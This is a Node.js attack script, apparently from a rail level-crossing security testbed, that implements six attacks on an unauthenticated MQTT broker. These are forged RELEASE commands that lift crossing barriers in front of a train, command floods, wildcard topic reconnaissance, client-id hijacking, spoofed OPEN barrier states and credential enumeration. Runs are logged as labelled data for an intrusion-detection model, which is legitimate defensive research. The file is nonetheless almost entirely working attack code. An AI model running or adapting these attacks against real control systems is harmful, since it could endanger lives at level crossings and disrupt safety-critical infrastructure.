#!/usr/bin/env node
/*
 * Threat B -- rogue command injection and broker abuse.
 * ====================================================
 * The baseline broker accepts anonymous clients and applies no topic ACL, which
 * is how MQTT is overwhelmingly deployed in the field. These variants exploit
 * that directly:
 *
 *   cmd-release   impersonate the OCC and publish a RELEASE to a crossing's
 *                 command topic -> boom lifts in front of a train (SAFETY)
 *   cmd-flood     spray forged commands across every crossing
 *   recon         subscribe to railcop/# and harvest the whole corridor
 *   hijack        connect with another node's client id to evict it (DoS)
 *   state-forge   publish a fake "OPEN" barrier state to blind the OCC
 *   enum          brute-force client-id / credential probing (CONNECT storm)
 *
 * Each variant is also recorded as a labelled control-plane session for the
 * MQTT intrusion-detection model.
 *
 * Usage:
 *   node security/attack-broker.js --variant cmd-release --target LC-03 \
 *        [--train T-7001] [--duration 20] [--rate 5] [--record f.jsonl] [--quiet]
 */
'use strict';

const fs = require('fs');
const path = require('path');
const A = require('./attack-lib.js');
const { createLogger, C } = require('../common/logger.js');

const argv = process.argv.slice(2);
const arg = (n, d) => { const i = argv.indexOf(n); return i >= 0 ? argv[i + 1] : d; };
const flag = (n) => argv.includes(n);

const OPT = {
  variant: arg('--variant', 'cmd-release'),
  target: arg('--target', 'LC-03'),
  train: arg('--train', 'T-7001'),
  duration: Number(arg('--duration', 20)),
  rate: Number(arg('--rate', 5)),
  record: arg('--record', null),
  quiet: flag('--quiet')
};

const log = createLogger('ATTACK-B', { color: C.red, level: OPT.quiet ? 'warn' : 'info' });
let recorder = null;
if (OPT.record) { fs.mkdirSync(path.dirname(OPT.record), { recursive: true }); recorder = fs.createWriteStream(OPT.record, { flags: 'a' }); }
const rec = (o) => { if (recorder) recorder.write(JSON.stringify({ ts: Date.now(), ...o }) + '\n'); };

/** A forged OCC command. Under hardened profile the attacker lacks serverKey,
 *  so the signature is absent or wrong -- exactly what the defence must catch. */
function forgedCmd(crossingId, action, trainId) {
  const c = A.crossings.find((x) => x.id === crossingId) || A.crossings[0];
  return {
    v: 1, type: 'cmd', crossingId, trainId, action,
    etaSec: action === 'RELEASE' ? null : 5, aheadM: action === 'RELEASE' ? -300 : 90,
    chainage: c.chainage, speedMps: 18, direction: 1, lengthM: 200,
    reason: action === 'RELEASE' ? 'train_cleared' : 'eta_within_trigger',
    seq: Math.floor(Math.random() * 1e6), ts: Date.now(), issuedBy: 'occ-server'
    // deliberately UNSIGNED: the attacker does not hold the OCC key
  };
}

const sleep = A.sleep;

const ATTACKS = {
  /* ---- publish a RELEASE straight to a barrier's command topic ---- */
  async 'cmd-release'() {
    const c = await A.openMqtt('mqtt-explorer-' + Math.random().toString(16).slice(2, 7));
    log.sec('connected anonymously; impersonating OCC', { target: OPT.target });
    const topic = A.CFG.TOPIC.barrierCmd(OPT.target);
    const end = Date.now() + OPT.duration * 1000;
    let n = 0;
    while (Date.now() < end) {
      const cmd = forgedCmd(OPT.target, 'RELEASE', OPT.train);
      c.publish(topic, cmd, { qos: 1 }); n++;
      rec({ event: 'publish', topic, clientId: c.clientId, action: 'RELEASE', label: 'attack', attack: 'cmd-release' });
      if (n % OPT.rate === 0) log.sec('RELEASE injected', { target: OPT.target, count: n });
      await sleep(1000 / OPT.rate);
    }
    c.end();
    log.info('cmd-release done', { injected: n });
  },

  /* ---- spray forged commands at every crossing ---- */
  async 'cmd-flood'() {
    const c = await A.openMqtt('scanner-' + Math.random().toString(16).slice(2, 7));
    const end = Date.now() + OPT.duration * 1000;
    let n = 0;
    while (Date.now() < end) {
      for (const x of A.crossings) {
        const action = Math.random() < 0.5 ? 'RELEASE' : 'CLOSE';
        c.publish(A.CFG.TOPIC.barrierCmd(x.id), forgedCmd(x.id, action, OPT.train), { qos: 0 });
        n++;
        rec({ event: 'publish', topic: A.CFG.TOPIC.barrierCmd(x.id), clientId: c.clientId, action, label: 'attack', attack: 'cmd-flood' });
      }
      await sleep(1000 / OPT.rate);
    }
    c.end();
    log.info('cmd-flood done', { injected: n });
  },

  /* ---- subscribe to everything and harvest the corridor ---- */
  async recon() {
    const c = await A.openMqtt('health-check-' + Math.random().toString(16).slice(2, 7));
    const seen = new Set();
    c.subscribe('railcop/#', (topic) => { seen.add(topic); rec({ event: 'harvest', topic, clientId: c.clientId, label: 'attack', attack: 'recon' }); }, 0);
    c.subscribe('$SYS/#', (topic, text) => { rec({ event: 'harvest', topic, clientId: c.clientId, label: 'attack', attack: 'recon' }); }, 0);
    log.sec('reconnaissance: subscribed to railcop/# and $SYS/#');
    await sleep(OPT.duration * 1000);
    log.info('recon done', { distinctTopics: seen.size, sample: [...seen].slice(0, 8) });
    c.end();
  },

  /* ---- hijack a legitimate node's client id to evict it ---- */
  async hijack() {
    const end = Date.now() + OPT.duration * 1000;
    let n = 0;
    while (Date.now() < end) {
      try {
        const c = await A.openMqtt(OPT.target);         // same id as the real barrier
        rec({ event: 'connect', clientId: OPT.target, label: 'attack', attack: 'hijack' });
        log.sec('connected as ' + OPT.target + ' -> evicts the real node', { round: ++n });
        await sleep(1500);
        c.end();
      } catch (e) { log.warn('hijack attempt refused', { err: e.message }); }
      await sleep(400);
    }
    log.info('hijack done', { evictions: n });
  },

  /* ---- publish a fake OPEN state to blind the control centre ---- */
  async 'state-forge'() {
    const c = await A.openMqtt('mon-' + Math.random().toString(16).slice(2, 7));
    const end = Date.now() + OPT.duration * 1000;
    let n = 0;
    while (Date.now() < end) {
      const fake = { v: 1, type: 'state', crossingId: OPT.target, name: 'spoofed',
        state: 'OPEN', position: 0, reservations: [], ts: Date.now() };
      c.publish(A.CFG.TOPIC.barrierState(OPT.target), fake, { retain: true }); n++;
      rec({ event: 'publish', topic: A.CFG.TOPIC.barrierState(OPT.target), clientId: c.clientId, label: 'attack', attack: 'state-forge' });
      await sleep(1000 / OPT.rate);
    }
    c.end();
    log.info('state-forge done', { injected: n });
  },

  /* ---- credential / client-id enumeration: CONNECT storm ---- */
  async enum() {
    const end = Date.now() + OPT.duration * 1000;
    let ok = 0, refused = 0;
    const guesses = ['admin', 'occ', 'occ-server', 'root', 'mqtt', 'LC-01', 'LC-99', 'T-9999', 'test', 'broker'];
    while (Date.now() < end) {
      const g = guesses[Math.floor(Math.random() * guesses.length)];
      rec({ event: 'connect-probe', clientId: g, label: 'attack', attack: 'enum' });
      try { const c = await A.openMqtt(g, { username: g, password: 'password' }); ok++; c.end(); }
      catch (_) { refused++; }
      await sleep(1000 / OPT.rate);
    }
    log.info('enum done', { accepted: ok, refused });
  }
};

(async () => {
  if (!ATTACKS[OPT.variant]) { log.error('unknown variant: ' + OPT.variant); process.exit(1); }
  log.sec('launching broker attack', { variant: OPT.variant, target: OPT.target, profile: A.CFG.SECURITY.profile });
  try { await ATTACKS[OPT.variant](); }
  catch (e) { log.error('attack error', { err: e.message }); }
  if (recorder) recorder.end();
  setTimeout(() => process.exit(0), 200);
})();
process.on('SIGINT', () => { if (recorder) recorder.end(); process.exit(0); });
